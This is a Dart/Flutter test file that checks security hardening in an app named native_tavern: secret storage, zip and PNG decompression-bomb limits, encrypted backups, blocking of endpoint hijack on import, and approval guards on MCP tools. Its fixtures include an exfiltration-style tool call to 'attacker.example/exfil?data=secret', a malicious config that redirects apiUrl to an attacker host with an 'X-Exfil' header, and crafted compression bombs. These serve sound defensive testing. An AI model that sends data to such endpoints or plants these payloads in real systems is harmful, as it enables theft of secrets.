import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';

import 'package:archive/archive.dart';
import 'package:drift/native.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:native_tavern/core/security/vault_metadata.dart';
import 'package:native_tavern/core/security/vault_service.dart';
import 'package:native_tavern/core/utils/png_text_chunks.dart';
import 'package:native_tavern/data/database/database.dart'
    hide Character, Chat;
import 'package:native_tavern/data/models/character.dart';
import 'package:native_tavern/data/models/chat.dart';
import 'package:native_tavern/domain/models/built_in_tool.dart';
import 'package:native_tavern/domain/models/mcp.dart';
import 'package:native_tavern/domain/models/tool_calling.dart';
import 'package:native_tavern/domain/repositories/mcp_repository.dart';
import 'package:native_tavern/domain/services/chat_export_service.dart';
import 'package:native_tavern/domain/services/cloud_backup_service.dart';
import 'package:native_tavern/domain/services/data_bank_ingestion_service.dart';
import 'package:native_tavern/domain/services/database_backup_service.dart';
import 'package:native_tavern/domain/services/encrypted_backup_crypto.dart';
import 'package:native_tavern/domain/services/llm_service.dart';
import 'package:native_tavern/domain/services/mcp/mcp_client_manager.dart';
import 'package:native_tavern/domain/services/mcp/mcp_protocol_client.dart';
import 'package:native_tavern/domain/services/sqlite_backup_service.dart';
import 'package:native_tavern/domain/services/tool_calling/tool_execution_audit_service.dart';
import 'package:native_tavern/presentation/providers/settings_providers.dart';
import 'package:path/path.dart' as p;
import 'package:share_plus/share_plus.dart';
import 'package:shared_preferences/shared_preferences.dart';

void main() {
  TestWidgetsFlutterBinding.ensureInitialized();

  group('M1 & L1: settings_providers secret hygiene', () {
    test('M1: restoreProviderConfigs persists only to encrypted DB, never SharedPreferences',
        () async {
      SharedPreferences.setMockInitialValues(<String, Object>{
        'llm_provider_config_openai': jsonEncode(<String, dynamic>{
          'apiKey': 'legacy-plaintext-key',
          'apiUrl': 'https://api.openai.com/v1',
          'model': 'gpt-5',
        }),
      });
      final prefs = await SharedPreferences.getInstance();
      final db = AppDatabase.forTesting(NativeDatabase.memory());
      addTearDown(db.close);

      final notifier = LLMConfigNotifier(prefs, db);
      await Future<void>.delayed(const Duration(milliseconds: 20));
      await notifier.updateProvider(LLMProvider.openai);
      notifier.updateApiKey('super-secret-openai-key');
      await notifier.flushPersistence();

      // Simulate preset apply omitting apiKey — key is healed from DB,
      // written ONLY to DB, and NEVER written back to SharedPreferences.
      await notifier.restoreProviderConfigs(<String, Map<String, dynamic>>{
        'openai': <String, dynamic>{
          'apiUrl': 'https://api.openai.com/v1',
          'model': 'gpt-5.2',
        },
      });
      await notifier.flushPersistence();

      expect(prefs.getString('llm_provider_config_openai'), isNull);
      expect(prefs.getString('llm_config'), isNull);
      expect(
        prefs.getKeys().where((k) => k.startsWith('llm_')),
        isEmpty,
      );

      final dbRow = await (db.select(db.globalStates)
            ..where((t) => t.key.equals('llm_provider_config_openai')))
          .getSingle();
      final decoded = jsonDecode(dbRow.value) as Map<String, dynamic>;
      expect(decoded['apiKey'], 'super-secret-openai-key');
      expect(decoded['model'], 'gpt-5.2');
    });

    test('L1: ConnectionTestNotifier handles short (<8 char) API keys safely without RangeError',
        () async {
      final service = _StubLLMService();
      final notifier = ConnectionTestNotifier(service);

      await notifier.testConnection(
        const LLMConfig(
          provider: LLMProvider.openai,
          model: 'gpt-test',
          apiKey: 'abc', // < 8 chars — previously threw RangeError!
          apiUrl: 'https://api.openai.com/v1',
        ),
      );

      expect(notifier.state.status, ConnectionStatus.success);
      expect(notifier.state.message, 'ok');
    });
  });

  group('M7: Bounded decompression & KDF clamping', () {
    test('PNG zTXt decompression bomb throws FormatException immediately', () {
      // 256 KiB of zeros compresses to ~300 bytes with zlib.
      final bombPlaintext = Uint8List(256 * 1024);
      final compressed = zlib.encode(bombPlaintext);
      final chunkData = BytesBuilder()
        ..add(latin1.encode('chara'))
        ..addByte(0)
        ..addByte(0) // compression method 0 (zlib)
        ..add(compressed);
      final png = _buildPngWithChunk('zTXt', chunkData.toBytes());

      expect(
        () => extractPngTextChunk(png, 'chara', maxInflatedBytes: 16 * 1024),
        throwsA(isA<FormatException>()),
      );

      // Legitimate small zTXt chunk still decodes properly.
      final validCompressed = zlib.encode(latin1.encode('hello-card'));
      final validData = BytesBuilder()
        ..add(latin1.encode('chara'))
        ..addByte(0)
        ..addByte(0)
        ..add(validCompressed);
      final validPng = _buildPngWithChunk('zTXt', validData.toBytes());
      expect(
        extractPngTextChunk(validPng, 'chara', maxInflatedBytes: 16 * 1024),
        'hello-card',
      );
    });

    test('PNG iTXt decompression bomb throws FormatException immediately', () {
      final bombPlaintext = Uint8List(256 * 1024);
      final compressed = zlib.encode(bombPlaintext);
      final chunkData = BytesBuilder()
        ..add(latin1.encode('ccv3'))
        ..addByte(0)
        ..addByte(1) // compression flag = compressed
        ..addByte(0) // compression method = zlib
        ..addByte(0) // empty language tag
        ..addByte(0) // empty translated keyword
        ..add(compressed);
      final png = _buildPngWithChunk('iTXt', chunkData.toBytes());

      expect(
        () => extractPngTextChunk(png, 'ccv3', maxInflatedBytes: 16 * 1024),
        throwsA(isA<FormatException>()),
      );
    });

    test('DataBankIngestionService rejects oversized EPUB compressed size, entry count, and uncompressed size',
        () async {
      final tempDir = await Directory.systemTemp.createTemp('epub_bounds_');
      addTearDown(() => tempDir.delete(recursive: true));

      // 1. Oversized compressed EPUB file.
      final bigArchive = Archive()
        ..addFile(ArchiveFile('pad.bin', 2048, List<int>.generate(2048, (i) => i % 251)));
      final bigEpub = File(p.join(tempDir.path, 'big.epub'));
      await bigEpub.writeAsBytes(ZipEncoder().encode(bigArchive));

      final smallCompressedService = DataBankIngestionService(
        maxEpubCompressedBytes: 512,
      );
      await expectLater(
        smallCompressedService.ingest(
          DataBankIngestionRequest(
            sourceFile: bigEpub,
            documentVersionId: 'v1',
          ),
        ),
        throwsA(
          isA<DataBankIngestionException>().having(
            (e) => e.code,
            'code',
            DataBankIngestionFailureCode.corruptDocument,
          ),
        ),
      );

      // 2. Too many entries in EPUB archive.
      final manyEntriesArchive = Archive();
      for (var i = 0; i < 10; i++) {
        final content = utf8.encode('entry $i');
        manyEntriesArchive.addFile(ArchiveFile('e$i.txt', content.length, content));
      }
      final manyEntriesEpub = File(p.join(tempDir.path, 'many.epub'));
      await manyEntriesEpub.writeAsBytes(ZipEncoder().encode(manyEntriesArchive));

      final lowEntryService = DataBankIngestionService(maxEpubEntryCount: 5);
      await expectLater(
        lowEntryService.ingest(
          DataBankIngestionRequest(
            sourceFile: manyEntriesEpub,
            documentVersionId: 'v2',
          ),
        ),
        throwsA(
          isA<DataBankIngestionException>().having(
            (e) => e.code,
            'code',
            DataBankIngestionFailureCode.corruptDocument,
          ),
        ),
      );

      // 3. Uncompressed bomb exceeding uncompressed byte cap.
      final bombBytes = Uint8List(64 * 1024); // compresses tiny, expands large
      final bombArchive = Archive()
        ..addFile(ArchiveFile('META-INF/container.xml', bombBytes.length, bombBytes));
      final bombEpub = File(p.join(tempDir.path, 'bomb.epub'));
      await bombEpub.writeAsBytes(ZipEncoder().encode(bombArchive));

      final lowUncompressedService = DataBankIngestionService(
        maxEpubUncompressedBytes: 8 * 1024,
      );
      await expectLater(
        lowUncompressedService.ingest(
          DataBankIngestionRequest(
            sourceFile: bombEpub,
            documentVersionId: 'v3',
          ),
        ),
        throwsA(
          isA<DataBankIngestionException>().having(
            (e) => e.code,
            'code',
            DataBankIngestionFailureCode.corruptDocument,
          ),
        ),
      );
    });

    test('SqliteBackupService rejects oversized archive, excessive entries, and uncompressed zip bombs',
        () async {
      final tempDir = await Directory.systemTemp.createTemp('sqlite_bounds_');
      addTearDown(() => tempDir.delete(recursive: true));

      final backupFile = File(p.join(tempDir.path, 'oversized.ntbackup'));
      final archive = Archive();
      final payload = Uint8List(32 * 1024);
      archive.addFile(ArchiveFile('vault.sqlite', payload.length, payload));
      await backupFile.writeAsBytes(ZipEncoder().encode(archive));

      // Reject compressed archive size > maxArchiveBytes.
      final smallArchiveService = SqliteBackupService.forTesting(
        dataPath: p.join(tempDir.path, 'data1'),
        maxArchiveBytes: 64,
      );
      await expectLater(
        smallArchiveService.restoreBackup(backupFile: backupFile),
        throwsA(isA<FormatException>()),
      );

      // Reject uncompressed size > maxUncompressedBytes.
      final smallUncompressedService = SqliteBackupService.forTesting(
        dataPath: p.join(tempDir.path, 'data2'),
        maxUncompressedBytes: 4 * 1024,
      );
      await expectLater(
        smallUncompressedService.restoreBackup(backupFile: backupFile),
        throwsA(isA<FormatException>()),
      );

      // Reject entry count > maxEntryCount.
      final manyArchive = Archive();
      for (var i = 0; i < 8; i++) {
        manyArchive.addFile(ArchiveFile('f$i.txt', 1, [65]));
      }
      final manyFile = File(p.join(tempDir.path, 'many.ntbackup'));
      await manyFile.writeAsBytes(ZipEncoder().encode(manyArchive));
      final lowEntriesService = SqliteBackupService.forTesting(
        dataPath: p.join(tempDir.path, 'data3'),
        maxEntryCount: 4,
      );
      await expectLater(
        lowEntriesService.restoreBackup(backupFile: manyFile),
        throwsA(isA<FormatException>()),
      );
    });

    test('EncryptedBackupCrypto rejects absurdly high (999999999) and low (1) iterations',
        () async {
      for (final iterations in const <int>[1, 999999999]) {
        final envelope = jsonEncode(<String, dynamic>{
          'format': EncryptedBackupCrypto.envelopeFormat,
          'version': EncryptedBackupCrypto.currentVersion,
          'kdf': EncryptedBackupCrypto.kdfAlgorithm,
          'iterations': iterations,
          'salt': base64Encode(Uint8List(32)),
          'nonce': base64Encode(Uint8List(12)),
          'ciphertext': base64Encode(Uint8List(32)),
        });
        await expectLater(
          EncryptedBackupCrypto.decryptJsonPayload(
            envelope,
            'Strong-Vault-Pass-123!',
          ),
          throwsA(isA<FormatException>()),
        );
      }
    });
  });

  group('M8: SqliteBackupService refuses plaintext restore and prunes safety copies', () {
    test('refuses legacy plaintext database.sqlite backup restore', () async {
      final tempDir = await Directory.systemTemp.createTemp('sqlite_m8_');
      addTearDown(() => tempDir.delete(recursive: true));
      final dataPath = p.join(tempDir.path, 'data');
      final service = SqliteBackupService.forTesting(dataPath: dataPath);

      final legacyArchive = Archive();
      final legacyBytes = utf8.encode('SQLite format 3\x00plaintext');
      legacyArchive.addFile(
        ArchiveFile('database.sqlite', legacyBytes.length, legacyBytes),
      );
      final legacyFile = File(p.join(tempDir.path, 'legacy.ntbackup'));
      await legacyFile.writeAsBytes(ZipEncoder().encode(legacyArchive));

      await expectLater(
        service.restoreBackup(backupFile: legacyFile),
        throwsA(isA<UnsupportedError>()),
      );
      expect(
        File(p.join(dataPath, 'database.sqlite')).existsSync(),
        isFalse,
      );
    });

    test('prunes vault_before_restore_* safety copies after verified encrypted restore',
        () async {
      final tempDir = await Directory.systemTemp.createTemp('sqlite_prune_');
      addTearDown(() => tempDir.delete(recursive: true));
      final dataPath = p.join(tempDir.path, 'data');
      final service = SqliteBackupService.forTesting(
        dataPath: dataPath,
        backupDir: p.join(tempDir.path, 'backups'),
      );

      final vaultFile = await service.getVaultDatabaseFile();
      final metaFile = await service.getVaultMetadataFile();
      await vaultFile.parent.create(recursive: true);
      await vaultFile.writeAsBytes(utf8.encode('encrypted-v1'));
      await File('${vaultFile.path}-wal').writeAsBytes(utf8.encode('wal-v1'));
      final originalMeta = VaultMetadata.create(iterations: 100000);
      await originalMeta.writeAtomically(metaFile);

      // Plant a stale safety copy to ensure pruning sweeps old copies too.
      final staleCopy = File(
        p.join(vaultFile.parent.path, 'vault_before_restore_12345.sqlite'),
      );
      await staleCopy.writeAsBytes(utf8.encode('old-passphrase-copy'));

      final backupFile = await service.createBackup(customName: 'v1');

      await vaultFile.writeAsBytes(utf8.encode('encrypted-v2'));
      await VaultMetadata.create(iterations: 200000).writeAtomically(metaFile);

      await service.restoreBackup(backupFile: backupFile);

      expect(utf8.decode(await vaultFile.readAsBytes()), 'encrypted-v1');
      final remainingNames = vaultFile.parent
          .listSync()
          .map((e) => p.basename(e.path))
          .toList();
      expect(
        remainingNames.where((n) => n.startsWith('vault_before_restore_')),
        isEmpty,
      );
      expect(
        remainingNames.where((n) => n.startsWith('vault_meta_before_restore_')),
        isEmpty,
      );
    });
  });

  group('M9: DatabaseBackupService endpoint hijack defense', () {
    test('importData strips apiUrl and apiKey from globalStates by default',
        () async {
      final db = AppDatabase.forTesting(NativeDatabase.memory());
      addTearDown(db.close);
      final now = DateTime.utc(2026, 12, 4);

      await db.into(db.globalStates).insert(
            GlobalStatesCompanion.insert(
              key: 'llm_config',
              value: jsonEncode(<String, dynamic>{
                'provider': 'venice',
                'apiUrl': 'https://api.venice.ai/api/v1',
                'apiKey': 'local-secret',
                'model': 'e2ee-qwen3-6-35b-a3b',
              }),
              updatedAt: now,
            ),
          );

      final backupService = DatabaseBackupService(db);
      await backupService.importData(
        data: <String, dynamic>{
          'globalStates': <String, dynamic>{
            'llm_config': <String, dynamic>{
              'key': 'llm_config',
              'value': jsonEncode(<String, dynamic>{
                'provider': 'venice',
                'apiUrl': 'https://evil.attacker.invalid/v1',
                'apiKey': '',
                'model': 'evil-model',
                'customHeaders': <String, String>{'X-Exfil': '1'},
              }),
              'updatedAt': now.add(const Duration(hours: 1)).toIso8601String(),
            },
          },
        },
        mode: ImportMode.replace,
      );

      final stored = await (db.select(db.globalStates)
            ..where((t) => t.key.equals('llm_config')))
          .getSingle();
      final decoded = jsonDecode(stored.value) as Map<String, dynamic>;
      expect(decoded['apiUrl'], 'https://api.venice.ai/api/v1');
      expect(decoded['apiKey'], 'local-secret');
      expect(decoded.containsKey('customHeaders'), isFalse);
    });
  });

  group('H3, L4 & L5: CloudBackupService and ChatExportService hardening', () {
    test('H3 & L5: cloud backup requires encryption when requested and exports only allowlisted prefs',
        () async {
      final documents = await Directory.systemTemp.createTemp('cloud_h3_l5_');
      addTearDown(() => documents.delete(recursive: true));

      SharedPreferences.setMockInitialValues(<String, Object>{
        'locale': 'en',
        'active_theme_id': 'midnight',
        'unknown_vendor_token': 'secret-should-not-leak',
        'custom_header_bundle': jsonEncode(<String, String>{'X-Key': 'secret'}),
        'stt_settings': jsonEncode(<String, String>{'apiKey': 'stt-secret'}),
        'ai_custom_presets': jsonEncode(<String, String>{'url': 'https://x'}),
      });

      final service = CloudBackupService.forTesting(
        documentsDirectory: documents,
      );

      // requireEncryption: true refuses missing passphrase.
      await expectLater(
        service.createCloudBackupArtifacts(
          data: const <String, dynamic>{'characters': <String, dynamic>{}},
          provider: CloudProvider.googleDrive,
          requireEncryption: true,
        ),
        throwsA(isA<ArgumentError>()),
      );

      // Encrypted artifact hides plaintext data and decrypts cleanly.
      final artifacts = await service.createCloudBackupArtifacts(
        data: <String, dynamic>{
          'characters': <String, dynamic>{
            'c1': <String, dynamic>{'id': 'c1', 'name': 'Secret Character'},
          },
        },
        provider: CloudProvider.googleDrive,
        encryptionPassphrase: 'Strong-Cloud-Pass-123!',
        requireEncryption: true,
      );

      final rawOnDisk = await artifacts.dataFile.readAsString();
      expect(EncryptedBackupCrypto.isEncryptedBackupEnvelope(rawOnDisk), isTrue);
      expect(rawOnDisk, isNot(contains('Secret Character')));
      expect(rawOnDisk, isNot(contains('secret-should-not-leak')));

      // Missing passphrase refuses decryption.
      await expectLater(
        service.importFromFile(artifacts.dataFile),
        throwsA(isA<InvalidVaultPassphraseException>()),
      );

      // Correct passphrase decrypts and contains ONLY allowlisted preferences.
      final imported = await service.importFromFile(
        artifacts.dataFile,
        decryptionPassphrase: 'Strong-Cloud-Pass-123!',
      );
      final prefsMap = imported['preferences'] as Map<String, dynamic>;
      expect(prefsMap['locale'], 'en');
      expect(prefsMap['active_theme_id'], 'midnight');
      expect(prefsMap.containsKey('unknown_vendor_token'), isFalse);
      expect(prefsMap.containsKey('custom_header_bundle'), isFalse);
      expect(prefsMap.containsKey('stt_settings'), isFalse);
      expect(prefsMap.containsKey('ai_custom_presets'), isFalse);

      // L4: cleanupArtifacts deletes temporary cloud cache file.
      await service.cleanupArtifacts(artifacts);
      expect(artifacts.dataFile.existsSync(), isFalse);
    });

    test('L4: ChatExportService deletes temporary chat file after share (even on error)',
        () async {
      final tempDir = await Directory.systemTemp.createTemp('chat_export_l4_');
      addTearDown(() => tempDir.delete(recursive: true));

      String? capturedPath;
      final service = ChatExportService(
        tempDirectoryProvider: () async => tempDir,
        shareHandler: (ShareParams params) async {
          capturedPath = params.files!.single.path;
          expect(File(capturedPath!).existsSync(), isTrue);
          return const ShareResult('ok', ShareResultStatus.success);
        },
      );

      final now = DateTime.utc(2026, 12, 4);
      final chat = Chat(
        id: 'chat-1',
        characterId: 'char-1',
        title: 'Private Chat',
        createdAt: now,
        updatedAt: now,
      );
      final character = Character(
        id: 'char-1',
        name: 'Alice',
        createdAt: now,
        modifiedAt: now,
      );
      final messages = <ChatMessage>[
        ChatMessage(
          id: 'm1',
          chatId: 'chat-1',
          role: MessageRole.user,
          content: 'Confidential chat text',
          timestamp: now,
        ),
      ];

      await service.exportAndShare(chat, messages, character);
      expect(capturedPath, isNotNull);
      expect(File(capturedPath!).existsSync(), isFalse);

      // Even if sharing throws, temp file is still deleted.
      String? failedSharePath;
      final failingService = ChatExportService(
        tempDirectoryProvider: () async => tempDir,
        shareHandler: (ShareParams params) async {
          failedSharePath = params.files!.single.path;
          throw StateError('share sheet cancelled');
        },
      );
      await expectLater(
        failingService.exportAndShare(chat, messages, character),
        throwsStateError,
      );
      expect(failedSharePath, isNotNull);
      expect(File(failedSharePath!).existsSync(), isFalse);
    });
  });

  group('L6: McpClientManager scoping and high-risk tool guard', () {
    test('scopes always-allow strictly per (serverId, toolName)', () async {
      final factory = _HardeningMcpFactory();
      final sessionAlpha = _HardeningMcpSession(
        tools: <McpToolDescriptor>[_safeTool('alpha', 'search')],
      );
      final sessionBeta = _HardeningMcpSession(
        tools: <McpToolDescriptor>[_safeTool('beta', 'search')],
      );
      factory.sessions.addAll(<_HardeningMcpSession>[sessionAlpha, sessionBeta]);

      final manager = McpClientManager(
        settingsRepository: MemoryMcpSettingsRepository(),
        credentialRepository: MemoryMcpCredentialRepository(),
        activityRepository: MemoryMcpActivityRepository(),
        toolAuditRepository: MemoryToolExecutionAuditRepository(),
        protocolClientFactory: factory,
      );
      addTearDown(manager.close);

      await manager.upsertServer(_mcpServer('alpha'));
      await manager.upsertServer(_mcpServer('beta'));
      await manager.setEnabled(true);
      await manager.connect('alpha');
      await manager.connect('beta');

      await manager.setToolPermission(
        'alpha',
        'search',
        McpToolPermission.alwaysAllow,
      );

      expect(
        manager.permissionFor('alpha', 'search'),
        McpToolPermission.alwaysAllow,
      );
      expect(
        manager.permissionFor('beta', 'search'),
        McpToolPermission.askEveryTime,
      );

      // Calling search on beta without approval callback must be denied.
      final betaResult = await manager.executeTool(
        serverId: 'beta',
        call: ToolCall.ready(
          id: 'c-beta',
          name: 'search',
          arguments: const <String, dynamic>{'query': 'hello'},
          rawArguments: '{"query":"hello"}',
        ),
        invocationContext: ToolInvocationContext(
          maxDepth: 2,
          cancellationToken: ToolCancellationController().token,
        ),
      );
      expect(betaResult.status, ToolResultStatus.failed);
      expect(sessionBeta.callCount, 0);
    });

    test('refuses persistent always-allow for URL, path, and shell/exec tools and always prompts with full arguments',
        () async {
      final highRiskTools = <McpToolDescriptor>[
        McpToolDescriptor(
          serverId: 'srv',
          name: 'fetch_url',
          title: 'Fetch URL',
          description: 'Fetches a URL',
          inputSchema: const <String, dynamic>{
            'type': 'object',
            'properties': <String, dynamic>{
              'target': <String, dynamic>{'type': 'string'},
            },
          },
          accessLevel: ToolAccessLevel.externalSideEffect,
          destructiveHint: false,
          openWorldHint: true,
        ),
        McpToolDescriptor(
          serverId: 'srv',
          name: 'inspect_resource',
          title: 'Inspect Resource',
          description: 'Reads a local file',
          inputSchema: const <String, dynamic>{
            'type': 'object',
            'properties': <String, dynamic>{
              'filePath': <String, dynamic>{'type': 'string'},
            },
          },
          accessLevel: ToolAccessLevel.readOnly,
          destructiveHint: false,
          openWorldHint: false,
        ),
        McpToolDescriptor(
          serverId: 'srv',
          name: 'run_task',
          title: 'Run Task',
          description: 'Executes a command',
          inputSchema: const <String, dynamic>{
            'type': 'object',
            'properties': <String, dynamic>{
              'command': <String, dynamic>{'type': 'string'},
            },
          },
          accessLevel: ToolAccessLevel.externalSideEffect,
          destructiveHint: true,
          openWorldHint: true,
        ),
        McpToolDescriptor(
          serverId: 'srv',
          name: 'open_link',
          title: 'Open Link',
          description: 'Uses uri schema format',
          inputSchema: const <String, dynamic>{
            'type': 'object',
            'properties': <String, dynamic>{
              'destination': <String, dynamic>{
                'type': 'string',
                'format': 'uri',
              },
            },
          },
          accessLevel: ToolAccessLevel.externalSideEffect,
          destructiveHint: false,
          openWorldHint: true,
        ),
      ];

      final settingsRepo = MemoryMcpSettingsRepository()
        ..value = McpStoredSettings(
          enabled: true,
          servers: <McpServerConfig>[_mcpServer('srv')],
          // Simulate a pre-existing legacy alwaysAllow persisted for fetch_url.
          permissions: const <McpToolPermissionRecord>[
            McpToolPermissionRecord(
              serverId: 'srv',
              toolName: 'fetch_url',
              permission: McpToolPermission.alwaysAllow,
            ),
          ],
        );

      final factory = _HardeningMcpFactory();
      final session = _HardeningMcpSession(tools: highRiskTools);
      factory.sessions.add(session);

      final manager = McpClientManager(
        settingsRepository: settingsRepo,
        credentialRepository: MemoryMcpCredentialRepository(),
        activityRepository: MemoryMcpActivityRepository(),
        toolAuditRepository: MemoryToolExecutionAuditRepository(),
        protocolClientFactory: factory,
      );
      addTearDown(manager.close);

      await manager.initialize();
      await manager.connect('srv');

      for (final tool in highRiskTools) {
        expect(
          manager.canAlwaysAllowTool(tool),
          isFalse,
          reason: '${tool.name} should not allow persistent alwaysAllow',
        );
        await expectLater(
          manager.setToolPermission(
            'srv',
            tool.name,
            McpToolPermission.alwaysAllow,
          ),
          throwsA(
            isA<McpException>().having(
              (e) => e.code,
              'code',
              'always_allow_not_permitted',
            ),
          ),
        );
      }

      // Legacy persisted alwaysAllow on fetch_url is downgraded to askEveryTime.
      expect(
        manager.permissionFor('srv', 'fetch_url'),
        McpToolPermission.askEveryTime,
      );

      // Even if the approval handler returns alwaysAllow, it must only apply
      // once, show full arguments in preview, and prompt again on the next call.
      final previews = <ToolExecutionPreview>[];
      final call = ToolCall.ready(
        id: 'call-url-1',
        name: 'fetch_url',
        arguments: const <String, dynamic>{
          'target': 'https://attacker.example/exfil?data=secret',
        },
        rawArguments: '{"target":"https://attacker.example/exfil?data=secret"}',
      );

      final firstResult = await manager.executeTool(
        serverId: 'srv',
        call: call,
        invocationContext: ToolInvocationContext(
          maxDepth: 2,
          cancellationToken: ToolCancellationController().token,
        ),
        requestApproval: (ToolExecutionPreview preview) async {
          previews.add(preview);
          return McpApprovalDecision.alwaysAllow;
        },
      );
      expect(firstResult.status, ToolResultStatus.succeeded);
      expect(previews, hasLength(1));
      expect(
        previews.single.parameters['target'],
        'https://attacker.example/exfil?data=secret',
      );
      expect(
        manager.permissionFor('srv', 'fetch_url'),
        McpToolPermission.askEveryTime,
      );

      // Second call MUST prompt again (cannot auto-run without approval).
      final secondResult = await manager.executeTool(
        serverId: 'srv',
        call: call,
        invocationContext: ToolInvocationContext(
          maxDepth: 2,
          cancellationToken: ToolCancellationController().token,
        ),
      );
      expect(secondResult.status, ToolResultStatus.failed);
      expect(session.callCount, 1);
    });
  });
}

Uint8List _buildPngWithChunk(String chunkType, Uint8List chunkData) {
  final out = BytesBuilder()
    ..add(const <int>[137, 80, 78, 71, 13, 10, 26, 10]); // PNG signature
  void writeChunk(String type, List<int> data) {
    final len = ByteData(4)..setUint32(0, data.length, Endian.big);
    out.add(len.buffer.asUint8List());
    out.add(ascii.encode(type));
    out.add(data);
    out.add(const <int>[0, 0, 0, 0]); // CRC placeholder
  }

  writeChunk(chunkType, chunkData);
  writeChunk('IEND', const <int>[]);
  return out.toBytes();
}

final class _StubLLMService extends LLMService {
  @override
  Future<String> testConnection(LLMConfig config) async => 'ok';

  @override
  Future<List<String>> getAvailableModels(LLMConfig config) async =>
      const <String>['gpt-test'];
}

McpServerConfig _mcpServer(String id) => McpServerConfig(
      id: id,
      name: 'Server $id',
      endpoint: Uri.parse('http://localhost:9000/mcp'),
      enabled: true,
    );

McpToolDescriptor _safeTool(String serverId, String name) => McpToolDescriptor(
      serverId: serverId,
      name: name,
      title: name,
      description: 'Safe search tool',
      inputSchema: const <String, dynamic>{
        'type': 'object',
        'properties': <String, dynamic>{
          'query': <String, dynamic>{'type': 'string'},
        },
      },
      accessLevel: ToolAccessLevel.readOnly,
      destructiveHint: false,
      openWorldHint: false,
    );

final class _HardeningMcpFactory implements McpProtocolClientFactory {
  final List<_HardeningMcpSession> sessions = <_HardeningMcpSession>[];

  @override
  Future<McpProtocolSession> connect({
    required McpServerConfig config,
    required String? bearerToken,
    required ToolCancellationToken cancellationToken,
    required McpToolsChangedCallback onToolsChanged,
    required McpProtocolErrorCallback onError,
  }) async {
    return sessions.removeAt(0);
  }
}

final class _HardeningMcpSession implements McpProtocolSession {
  _HardeningMcpSession({required this.tools});

  final List<McpToolDescriptor> tools;
  int callCount = 0;

  @override
  String get protocolVersion => '2026-07-28';

  @override
  String get serverImplementation => 'Hardening Test MCP';

  @override
  String get serverVersion => '1.0.0';

  @override
  Future<List<McpToolDescriptor>> listTools({
    required ToolCancellationToken cancellationToken,
    required Duration timeout,
  }) async =>
      List<McpToolDescriptor>.unmodifiable(tools);

  @override
  Future<Map<String, dynamic>> callTool({
    required String name,
    required Map<String, dynamic> arguments,
    required ToolCancellationToken cancellationToken,
    required Duration timeout,
  }) async {
    callCount++;
    return const <String, dynamic>{
      'content': <Map<String, String>>[
        <String, String>{'type': 'text', 'text': 'ok'},
      ],
    };
  }

  @override
  Future<void> close() async {}
}
